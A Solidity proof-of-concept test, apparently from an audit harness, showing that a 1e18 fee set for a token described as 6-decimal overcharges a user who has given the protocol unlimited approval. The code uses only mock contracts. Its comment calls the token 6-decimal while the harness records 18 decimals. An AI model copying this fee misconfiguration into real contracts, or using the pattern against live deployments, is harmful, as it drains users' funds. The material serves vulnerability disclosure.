// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9113_L00_r2 is ExhibitHarness {
    MockERC20 internal usdc;
    address internal constant USER = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_extra_approval", 1);

        usdc = new MockERC20();
        _measureToken(address(usdc));
        _victim(USER);
        _attacker(USER);
        _protocol(address(blueprint));

        // Owner registers a 6-decimal token and sets a 1e18 fee (18-decimal convention)
        blueprint.addPaymentAddress(address(usdc));
        blueprint.setCreateAgentTokenCost(address(usdc), 1e18);

        // Victim has enough balance and approves the protocol
        usdc.mint(USER, 1_000_000e18);
        vm.startPrank(USER);
        usdc.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = usdc.balanceOf(USER);
        blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            address(usdc)
        );
        uint256 afterBal = usdc.balanceOf(USER);
        vm.stopPrank();

        // Overcharge: 1e18 base units transferred instead of 1e6 (1 USDC)
        assertEq(beforeBal - afterBal, 1e18, "overcharge not 1e18");
    }
}
